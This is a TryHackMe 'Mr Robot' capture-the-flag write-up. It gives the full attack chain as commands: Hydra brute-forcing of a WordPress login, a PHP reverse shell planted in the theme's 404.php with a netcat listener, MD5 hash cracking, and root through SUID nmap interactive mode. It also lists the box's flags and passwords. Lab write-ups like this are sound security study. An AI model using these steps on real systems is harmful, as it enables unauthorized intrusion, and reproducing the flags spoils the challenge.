---
tags:
  - CTF
  - TryHackMe
  - writeup
  - brute-force
  - hydra
  - linux
  - privesc
  - reverse-shell
  - suid
  - wordpress
  - web
  - linux-privesc
difficulty: Medium
platform: TryHackMe
date: 2026-03-25
status: Pwned ✅
---

# Mr Robot CTF — TryHackMe

## Summary
A Mr. Robot-themed box. Three keys hidden across the system. Involves a WordPress site, credential brute-forcing, and SUID-based privilege escalation.

---

## Flags

| Key | Value |
|---|---|
| Key 1 | `073403c8a58a1f80d943455fb30724b9` |
| Key 2 | `822c73956184f694993bede3eb39f959` |
| Key 3 | `04787ddef27c3dee1ee161b21670b4e4` |

---

## Enumeration
```bash
nmap -sC -sV -T4 <IP>
# Ports: 80 (HTTP), 443 (HTTPS), 22 (SSH — filtered)

gobuster dir -u http://<IP> -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
# Finds: /wp-login, /wp-admin, /robots.txt, /license, /readme
```

---

## Key 1 — robots.txt

Straightforward. `robots.txt` discloses both the first key and the wordlist used later.

```bash
curl http://<IP>/robots.txt
# User-agent: *
# fsocity.dic
# key-1-of-3.txt

curl http://<IP>/key-1-of-3.txt
# 073403c8a58a1f80d943455fb30724b9

curl http://<IP>/fsocity.dic -o fsocity.dic
wc -l fsocity.dic
# 858160 lines — needs dedup before brute-forcing

sort -u fsocity.dic > fsocity_uniq.dic
wc -l fsocity_uniq.dic
# ~11k lines
```

> [!tip] Dedup Wordlists Before Brute-Forcing
> `fsocity.dic` has 858k lines but only ~11k unique entries. `sort -u` before feeding to Hydra is the difference between a 2-minute and 2-hour brute-force.

---

## Key 2 — WordPress Shell → User Flag

### Step 1: Enumerate WordPress username

```bash
# WordPress login returns different errors for valid vs invalid usernames
# Try "elliot" — Mr. Robot character, valid username confirmed by error message difference
```

Valid username: `elliot`

### Step 2: Brute-force password with Hydra

```bash
hydra -l elliot -P fsocity_uniq.dic <IP> http-post-form \
  "/wp-login.php:log=^USER^&pwd=^PASS^&wp-submit=Log+In:ERROR"
# Password: ER28-0652
```

### Step 3: WordPress reverse shell via Theme Editor

Log in to `/wp-admin` as `elliot:ER28-0652`.

Appearance → Theme Editor → 404.php → replace with php-reverse-shell (pentestmonkey).

```bash
# Set up listener
nc -lvnp 4444

# Trigger the shell
curl http://<IP>/wp-content/themes/twentyfifteen/404.php
```

Shell lands as `daemon`.

> [!tip] WP Theme Editor 404.php as Shell Vector
> 404.php is the cleanest target for injecting a reverse shell -- it won't break the live site and is trivially triggered by curling any nonexistent page path.

### Step 4: Lateral movement to robot

```bash
ls /home/robot/
# key-2-of-3.txt  password.raw-md5

cat /home/robot/password.raw-md5
# robot:c3fcd3d76192e4007dfb496cca67e13b

# Crack MD5 offline or via CrackStation
# Password: abcdefghijklmnopqrstuvwxyz

su robot
# Password: abcdefghijklmnopqrstuvwxyz

cat /home/robot/key-2-of-3.txt
# 822c73956184f694993bede3eb39f959
```

---

## Key 3 — SUID Privesc via nmap

### Find SUID binaries

```bash
find / -perm -4000 -type f 2>/dev/null
# /usr/local/bin/nmap  <-- unusual, nmap with SUID
```

### nmap interactive mode (GTFOBins)

Old versions of nmap (2.02–5.21) had an `--interactive` mode that drops to a shell.

> [!note] SUID nmap -- GTFOBins Classic
> Modern nmap removed `--interactive`, but it still appears on older CTF boxes and legacy systems. Always check `find / -perm -4000 2>/dev/null` after landing a shell -- unexpected SUID binaries are immediate privesc candidates.

```bash
nmap --interactive
# nmap> !sh
# # whoami
# root

cat /root/key-3-of-3.txt
# 04787ddef27c3dee1ee161b21670b4e4
```

---

## Attack Chain Summary

```
robots.txt → Key 1 + fsocity.dic wordlist
  → Hydra brute-force WP login (elliot:ER28-0652)
  → WP Theme Editor PHP reverse shell → daemon shell
  → /home/robot/password.raw-md5 → crack → su robot → Key 2
  → SUID nmap --interactive → !sh → root → Key 3
```

---

## Key Concepts

**WordPress username enumeration**
WP login returns distinct error messages for "invalid username" vs "incorrect password." This lets you confirm valid usernames before brute-forcing passwords — cuts the attack surface significantly.

**Wordlist deduplication**
`fsocity.dic` has 858k lines but only ~11k unique entries. Always `sort -u` before feeding to Hydra — the difference between a 2-minute and 2-hour brute-force.

**WP Theme Editor as a shell vector**
Any WordPress admin can edit theme PHP files directly in the browser. 404.php is the cleanest target — it won't break the live site and is trivially triggered with a curl to a nonexistent page. This is a very common CTF and real-world vector.

**MD5 raw password storage**
The `password.raw-md5` file stores the hash in `user:hash` format. Weak MD5 hashes for dictionary words crack instantly on CrackStation or hashcat mode 0.

**SUID nmap — GTFOBins classic**
nmap versions 2.02–5.21 supported `--interactive` mode. With SUID root set, `!sh` inside interactive mode drops a root shell. Modern nmap removed `--interactive` — but it still appears in older CTF boxes and legacy systems.

---

## Tools

| Tool | Purpose |
|---|---|
| `nmap` | Port scan + SUID privesc |
| `gobuster` | Web directory enumeration |
| `hydra` | WordPress login brute-force |
| `curl` | Trigger reverse shell via 404.php |
| `nc` | Reverse shell listener |
| `hashcat` / CrackStation | Crack MD5 hash |

---

## Lessons Learned

1. **`robots.txt` is always worth reading.** On a real engagement it often discloses staging paths, backup directories, or admin panels the owner doesn't want indexed but forgot to protect.

2. **Dedup your wordlists.** `sort -u` is a one-second habit that routinely cuts brute-force time by 90%.

3. **SUID audit is non-negotiable post-shell.** `find / -perm -4000 2>/dev/null` should be the second or third command after landing a shell. Unexpected SUID binaries (nmap, vim, python, bash) are immediate privesc candidates via GTFOBins.

4. **WordPress admin = code execution.** If you ever land WP admin credentials on a pentest, you have RCE. Document it as critical regardless of what the client thinks about "just a CMS login."

---

## Tools Used

| Tool | Purpose |
|------|---------|
| `nmap` | Port scanning / service enumeration |
| `gobuster` | Directory brute-forcing |
| `hydra` | Brute-force authentication |
| `hashcat` | Password hash cracking |
| `netcat` | Reverse shell listener / networking |
| `curl` | HTTP requests / API interaction |
| `ssh` | Remote shell access |

---

*TryHackMe — Mr Robot CTF | Pwned*
